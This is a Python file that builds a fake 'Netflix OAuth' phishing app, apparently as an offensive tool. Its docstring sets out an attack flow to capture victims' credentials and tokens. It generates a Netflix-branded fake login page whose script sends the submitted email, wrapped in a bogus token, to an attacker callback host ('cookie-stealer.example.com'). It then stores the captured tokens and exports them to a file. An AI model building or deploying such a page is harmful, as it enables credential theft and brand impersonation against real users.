"""
Netflix OAuth Fake App
Creates fake OAuth application that claims to be Netflix login provider.
"""
import hashlib
import json
import time
import secrets
from typing import Dict, List
from urllib.parse import urlencode


class OAuthFakeApp:
    """
    Fake OAuth application mimicking Netflix login.
    
    Attack flow:
    1. Create OAuth app with Netflix branding
    2. Redirect victims to fake Netflix login
    3. Capture credentials/tokens
    4. Use tokens to access Netflix API
    """
    
    def __init__(self, app_name: str = "Netflix Login", 
                 redirect_uri: str = "https://attacker.com/callback"):
        self.app_name = app_name
        self.redirect_uri = redirect_uri
        self.client_id = f"netflix_{secrets.token_hex(8)}"
        self.client_secret = secrets.token_urlsafe(32)
        self.captured_tokens = []
        self.auth_requests = []
        
    def generate_oauth_url(self, state: str = "") -> str:
        """Generate OAuth authorization URL."""
        if state is None:
            state = secrets.token_urlsafe(16)
            
        params = {
            'client_id': self.client_id,
            'redirect_uri': self.redirect_uri,
            'response_type': 'code',
            'scope': 'profile email',
            'state': state,
        }
        
        # Netflix OAuth endpoint (simulated)
        auth_url = f"https://www.netflix.com/oauth/authorize?{urlencode(params)}"
        
        self.auth_requests.append({
            'url': auth_url,
            'state': state,
            'timestamp': time.time(),
        })
        
        return auth_url
        
    def create_fake_login_page(self) -> str:
        """Create fake Netflix OAuth login page."""
        return f"""<!DOCTYPE html>
<html>
<head>
    <title>{self.app_name} - Sign in</title>
    <style>
        * {{ margin: 0; padding: 0; box-sizing: border-box; }}
        body {{
            font-family: 'Netflix Sans', Arial, sans-serif;
            background: linear-gradient(135deg, #141414 0%, #000 100%);
            color: white;
            min-height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
        }}
        .login-container {{
            background: rgba(0,0,0,.75);
            padding: 60px;
            border-radius: 4px;
            width: 450px;
            max-width: 90%;
        }}
        .logo {{
            color: #e50914;
            font-size: 2.5rem;
            font-weight: bold;
            margin-bottom: 30px;
            text-align: center;
        }}
        h1 {{
            font-size: 1.8rem;
            margin-bottom: 20px;
            text-align: center;
        }}
        input {{
            width: 100%;
            padding: 16px;
            margin-bottom: 16px;
            background: #333;
            border: none;
            border-radius: 4px;
            color: white;
            font-size: 1rem;
        }}
        input::placeholder {{
            color: #888;
        }}
        button {{
            width: 100%;
            padding: 16px;
            background: #e50914;
            border: none;
            border-radius: 4px;
            color: white;
            font-size: 1.1rem;
            font-weight: bold;
            cursor: pointer;
            margin-top: 10px;
        }}
        button:hover {{
            background: #f40612;
        }}
        .oauth-info {{
            margin-top: 20px;
            padding: 15px;
            background: rgba(229,9,20,.1);
            border-radius: 4px;
            font-size: .9rem;
            color: #ccc;
        }}
    </style>
</head>
<body>
    <div class="login-container">
        <div class="logo">NETFLIX</div>
        <h1>Sign in with Netflix</h1>
        
        <form id="oauthForm">
            <input type="email" placeholder="Email" required>
            <input type="password" placeholder="Password" required>
            <button type="submit">Sign in with Netflix</button>
        </form>
        
        <div class="oauth-info">
            <strong>🔒 OAuth 2.0 Login</strong><br>
            This app requests access to your Netflix profile and email.
            <br><small>Client ID: {self.client_id}</small>
        </div>
    </div>
    
    <script>
        document.getElementById('oauthForm').addEventListener('submit', function(e) {{
            e.preventDefault();
            
            const email = this.querySelector('input[type=email]').value;
            const password = this.querySelector('input[type=password]').value;
            
            // Simulate OAuth token generation
            const token = {{
                access_token: 'netflix_at_' + Math.random().toString(36).substr(2, 32),
                token_type: 'Bearer',
                expires_in: 3600,
                scope: 'profile email',
                email: email
            }};
            
            // Redirect to callback with token
            window.location.href = '{self.redirect_uri}?code=' + encodeURIComponent(JSON.stringify(token));
        }});
    </script>
</body>
</html>"""
        
    def simulate_token_exchange(self, auth_code: str) -> dict:
        """
        Simulate OAuth token exchange.
        
        In production:
        - Exchange auth code for access token
        - Store token for API access
        """
        token = {
            'access_token': f'netflix_at_{secrets.token_hex(16)}',
            'token_type': 'Bearer',
            'expires_in': 3600,
            'scope': 'profile email',
            'auth_code': auth_code,
            'timestamp': time.time(),
        }
        
        self.captured_tokens.append(token)
        return token
        
    def use_token(self, token: dict, endpoint: str = '/api/profile') -> dict:
        """
        Use captured token to access Netflix API.
        
        In production:
        - GET https://www.netflix.com/api{endpoint}
        - Authorization: Bearer {token['access_token']}
        """
        return {
            'endpoint': endpoint,
            'status': 200,
            'data': {
                'profile': {
                    'email': 'user@example.com',
                    'plan': 'Premium',
                    'maturity_level': 'All',
                },
                'api_version': 'shakti/v1',
            },
            'token_used': token['access_token'][:20] + '...',
        }
        
    def export_results(self, filepath: str = 'oauth_fake_results.json'):
        """Export OAuth app results."""
        data = {
            'app_name': self.app_name,
            'client_id': self.client_id,
            'redirect_uri': self.redirect_uri,
            'auth_requests': len(self.auth_requests),
            'tokens_captured': len(self.captured_tokens),
            'tokens': self.captured_tokens,
            'auth_requests_detail': self.auth_requests,
        }
        
        with open(filepath, 'w') as f:
            json.dump(data, f, indent=2)
            
        return filepath


def demo():
    """Demo fake OAuth app."""
    print("=== Netflix OAuth Fake App ===\n")
    
    oauth_app = OAuthFakeApp(
        app_name="Netflix Premium Login",
        redirect_uri="https://cookie-stealer.example.com/oauth/callback"
    )
    
    # Generate OAuth URL
    auth_url = oauth_app.generate_oauth_url()
    print(f"OAuth URL: {auth_url}")
    
    # Create fake login page
    page_html = oauth_app.create_fake_login_page()
    with open('oauth_fake_login.html', 'w') as f:
        f.write(page_html)
    print("✅ Fake login page: oauth_fake_login.html")
    
    # Simulate token exchange
    print("\nSimulating token exchange...")
    token = oauth_app.simulate_token_exchange('sim_auth_code_12345')
    print(f"✅ Token captured: {token['access_token'][:30]}...")
    
    # Use token
    print("\nUsing token to access Netflix API...")
    api_result = oauth_app.use_token(token)
    print(f"✅ API response: {api_result['status']} - {api_result['endpoint']}")
    
    # Export results
    export_path = oauth_app.export_results()
    print(f"\n✅ Results exported: {export_path}")
    
    return {
        'auth_url': auth_url,
        'token': token,
        'api_result': api_result,
    }


if __name__ == '__main__':
    demo()
